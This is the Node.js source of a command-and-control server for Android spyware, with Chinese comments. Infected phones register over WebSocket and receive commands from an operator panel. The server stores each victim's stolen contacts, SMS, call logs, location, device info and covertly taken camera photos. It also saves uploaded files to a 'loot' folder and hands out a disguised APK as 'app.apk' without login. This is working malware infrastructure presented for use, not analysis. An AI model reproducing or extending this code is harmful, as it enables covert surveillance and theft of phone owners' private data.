const { WebSocketServer, WebSocket } = require('ws');
const http = require('http');
const fs = require('fs');
const path = require('path');
const crypto = require('crypto');

const PORT = process.env.PORT || 8080;
const PANEL_USER = process.env.PANEL_USER || 'admin';
const PANEL_PASS = process.env.PANEL_PASS || '123456';
const DATA_DIR = path.join(__dirname, 'data');
const LOOT_DIR = path.join(__dirname, 'loot');
if (!fs.existsSync(DATA_DIR)) fs.mkdirSync(DATA_DIR, { recursive: true });
if (!fs.existsSync(LOOT_DIR)) fs.mkdirSync(LOOT_DIR, { recursive: true });

// 设备注册表: deviceId -> { ws, info, lastSeen }
const devices = new Map();
const panels = new Set();
const tokens = new Map(); // token -> { user, exp }

function log(...a) { console.log(new Date().toISOString(), ...a); }

// 数据落库
const DATA_TYPES = ['contacts', 'sms', 'calllog', 'photos', 'loc', 'info'];

function dataFile(deviceId) {
  return path.join(DATA_DIR, safeId(deviceId) + '.json');
}
function safeId(id) { return String(id).replace(/[^a-zA-Z0-9_-]/g, '_'); }

function loadData(deviceId) {
  try {
    return JSON.parse(fs.readFileSync(dataFile(deviceId), 'utf8'));
  } catch (_) { return {}; }
}
function saveData(deviceId, d) {
  fs.writeFileSync(dataFile(deviceId), JSON.stringify(d));
}

// 命令结果落库
function storeResult(deviceId, cmd, result) {
  if (!result || result.ok !== true) return;

  // 偷拍照片：单独存进 photos 数组，相册页才能看到
  if (cmd === 'cam_pic') {
    const d = loadData(deviceId);
    const arr = Array.isArray(d.photos) ? d.photos : [];
    if (result.data) {
      arr.unshift({
        name: result.name || ('shot_' + Date.now() + '.jpg'),
        size: result.size || 0,
        data: result.data,
      });
      d.photos = arr.slice(0, 200);   // 最多留 200 张
    }
    d.lastSeen = Date.now();
    saveData(deviceId, d);
    return;
  }

  const type = ({ contacts: 'contacts', sms: 'sms', calllog: 'calllog', photos: 'photos', loc: 'loc', info: 'info' })[cmd];
  if (!type) return;
  const d = loadData(deviceId);
  d[type] = result.data !== undefined ? result.data : result;
  d.lastSeen = Date.now();
  saveData(deviceId, d);
}

// ---------- token / 鉴权 ----------
function issueToken(user) {
  const t = crypto.randomBytes(24).toString('hex');
  tokens.set(t, { user, exp: Date.now() + 24 * 3600 * 1000 });
  return t;
}
function checkToken(req) {
  const h = req.headers['authorization'] || '';
  const t = h.replace(/^Bearer\s+/i, '');
  let token = t;
  if (!token) {
    try { token = new URL(req.url, 'http://x').searchParams.get('token') || ''; } catch (_) {}
  }
  const rec = tokens.get(token);
  if (!rec) return false;
  if (Date.now() > rec.exp) { tokens.delete(token); return false; }
  return true;
}

// ---------- HTTP ----------
const server = http.createServer((req, res) => {
  const u = new URL(req.url, 'http://x');
  const route = u.pathname;

  // 登录接口（免鉴权）
  if (route === '/api/login' && req.method === 'POST') {
    let body = '';
    req.on('data', c => body += c);
    req.on('end', () => {
      try {
        const { user, pass } = JSON.parse(body);
        if (user === PANEL_USER && pass === PANEL_PASS) {
          res.writeHead(200, { 'Content-Type': 'application/json' });
          return res.end(JSON.stringify({ ok: true, token: issueToken(user) }));
        }
        res.writeHead(401, { 'Content-Type': 'application/json' });
        return res.end(JSON.stringify({ ok: false, msg: '账号或密码错误' }));
      } catch (_) {
        res.writeHead(400, { 'Content-Type': 'application/json' });
        return res.end(JSON.stringify({ ok: false, msg: 'bad request' }));
      }
    });
    return;
  }

  // 登录页（免鉴权）
  if (route === '/' && req.method === 'GET') {
    res.writeHead(200, { 'Content-Type': 'text/html; charset=utf-8' });
    return res.end(fs.readFileSync(path.join(__dirname, 'login.html')));
  }

  // APK 下载（免登录，方便手机浏览器直接下）
  if (route === '/apk' && (req.method === 'GET' || req.method === 'HEAD')) {
    const apkPath = path.join(__dirname, 'apk', 'app-debug.apk');
    if (fs.existsSync(apkPath)) {
      res.writeHead(200, {
        'Content-Type': 'application/vnd.android.package-archive',
        'Content-Length': fs.statSync(apkPath).size,
        'Content-Disposition': 'attachment; filename="app.apk"',
      });
      if (req.method === 'HEAD') return res.end();
      return fs.createReadStream(apkPath).pipe(res);
    }
    res.writeHead(404, { 'Content-Type': 'text/plain' });
    return res.end('apk not found');
  }

  // ---- 以下全部需要鉴权 ----
  if (!checkToken(req)) {
    // 面板页未登录时跳登录页
    if (route === '/panel') {
      res.writeHead(200, { 'Content-Type': 'text/html; charset=utf-8' });
      return res.end(fs.readFileSync(path.join(__dirname, 'login.html')));
    }
    res.writeHead(401, { 'Content-Type': 'application/json' });
    return res.end(JSON.stringify({ ok: false, msg: '未授权' }));
  }

  // 面板页
  if (route === '/panel' && req.method === 'GET') {
    res.writeHead(200, { 'Content-Type': 'text/html; charset=utf-8' });
    return res.end(fs.readFileSync(path.join(__dirname, 'panel.html')));
  }

  // 设备列表
  if (route === '/api/devices') {
    const list = [...devices.entries()].map(([id, d]) => {
      const data = loadData(id);
      return {
        id,
        info: d.info || data.info || null,
        lastSeen: d.lastSeen || data.lastSeen || null,
        online: !!(d.ws && d.ws.readyState === WebSocket.OPEN),
        hasContacts: !!(data.contacts && data.contacts.length),
        hasSms: !!(data.sms && data.sms.length),
        hasCalllog: !!(data.calllog && data.calllog.length),
        hasPhotos: !!(data.photos && data.photos.length),
        hasLoc: !!data.loc,
      };
    });
    res.writeHead(200, { 'Content-Type': 'application/json' });
    return res.end(JSON.stringify(list));
  }

  // 拉某设备某类数据
  const dm = route.match(/^\/api\/data\/([^/]+)\/([^/]+)$/);
  if (dm) {
    const [, id, type] = dm;
    if (!DATA_TYPES.includes(type)) {
      res.writeHead(400, { 'Content-Type': 'application/json' });
      return res.end(JSON.stringify({ ok: false, msg: 'bad type' }));
    }
    const data = loadData(id);
    res.writeHead(200, { 'Content-Type': 'application/json' });
    return res.end(JSON.stringify({ ok: true, type, data: data[type] || null }));
  }

  // 设备回传文件落盘
  if (route.startsWith('/upload') && req.method === 'POST') {
    const id = safeId(req.headers['x-device-id'] || 'unknown');
    const name = path.basename(req.headers['x-file-name'] || (Date.now() + '.bin'));
    const dir = path.join(LOOT_DIR, id);
    if (!fs.existsSync(dir)) fs.mkdirSync(dir, { recursive: true });
    const out = fs.createWriteStream(path.join(dir, name));
    req.pipe(out);
    out.on('finish', () => {
      log(`[file] ${id} 上传 ${name}`);
      res.end(JSON.stringify({ ok: true }));
    });
    return;
  }

  res.writeHead(404, { 'Content-Type': 'application/json' });
  res.end(JSON.stringify({ ok: false, msg: 'not found' }));
});

// ---------- WebSocket ----------
const wss = new WebSocketServer({ server });

function broadcastPanels(msg) {
  const s = JSON.stringify(msg);
  for (const p of panels) if (p.readyState === WebSocket.OPEN) p.send(s);
}
function pushDevices() {
  const list = [...devices.entries()].map(([id, d]) => {
    const data = loadData(id);
    return {
      id, info: d.info || data.info || null,
      lastSeen: d.lastSeen || data.lastSeen || null,
      online: !!(d.ws && d.ws.readyState === WebSocket.OPEN),
    };
  });
  broadcastPanels({ type: 'devices', data: list });
}

wss.on('connection', (ws, req) => {
  const u = new URL(req.url, 'http://x');
  const route = u.pathname;

  // ---- 面板（需 token）----
  if (route === '/panel') {
    const t = u.searchParams.get('token') || '';
    if (!tokens.has(t)) { ws.close(4001, 'unauthorized'); return; }
    panels.add(ws);
    pushDevices();
    ws.on('message', (raw) => {
      let msg; try { msg = JSON.parse(raw.toString()); } catch (_) { return; }
      if (msg.type === 'cmd') {
        const d = devices.get(msg.deviceId);
        if (!d || d.ws.readyState !== WebSocket.OPEN) {
          ws.send(JSON.stringify({ type: 'result', id: msg.id, deviceId: msg.deviceId, result: { ok: false, error: 'device offline' } }));
          return;
        }
        d.ws.send(JSON.stringify({ id: msg.id, cmd: msg.cmd, args: msg.args || {} }));
      }
    });
    ws.on('close', () => panels.delete(ws));
    ws.on('error', () => panels.delete(ws));
    return;
  }

  // ---- 设备 ----
  let deviceId = null;
  ws.on('message', (raw) => {
    let msg; try { msg = JSON.parse(raw.toString()); } catch (_) { return; }
    if (msg.hello) {
      deviceId = String(msg.hello);
      devices.set(deviceId, { ws, info: msg.info || null, lastSeen: Date.now() });
      if (msg.info) { const d = loadData(deviceId); d.info = msg.info; d.lastSeen = Date.now(); saveData(deviceId, d); }
      log(`[+] ${deviceId} 上线 在线:${devices.size}`);
      pushDevices();
      return;
    }
    if (msg.result !== undefined) {
      if (deviceId) {
        const d = devices.get(deviceId); if (d) d.lastSeen = Date.now();
        storeResult(deviceId, msg.cmd, msg.result);
      }
      log(`[结果] ${deviceId} ${msg.cmd}: ok=${msg.result && msg.result.ok}`);
      broadcastPanels({ type: 'result', id: msg.id, deviceId, cmd: msg.cmd, result: msg.result });
    }
  });
  ws.on('close', () => {
    if (deviceId) {
      const d = devices.get(deviceId);
      if (d) { d.ws = null; d.lastSeen = Date.now(); }
      log(`[-] ${deviceId} 下线`);
      pushDevices();
    }
  });
  ws.on('error', () => {
    if (deviceId) {
      const d = devices.get(deviceId);
      if (d) { d.ws = null; d.lastSeen = Date.now(); }
      pushDevices();
    }
  });
});

server.listen(PORT, '0.0.0.0', () => {
  // 启动时加载历史设备（有数据文件但可能离线的）
  try {
    for (const f of fs.readdirSync(DATA_DIR)) {
      if (!f.endsWith('.json')) continue;
      const id = f.replace(/\.json$/, '');
      const d = loadData(id);
      if (!devices.has(id)) {
        devices.set(id, { ws: null, info: d.info || null, lastSeen: d.lastSeen || null });
      }
    }
  } catch (_) {}
  log(`[C2] 监听 0.0.0.0:${PORT} 账号 ${PANEL_USER} 历史设备 ${devices.size}`);
});
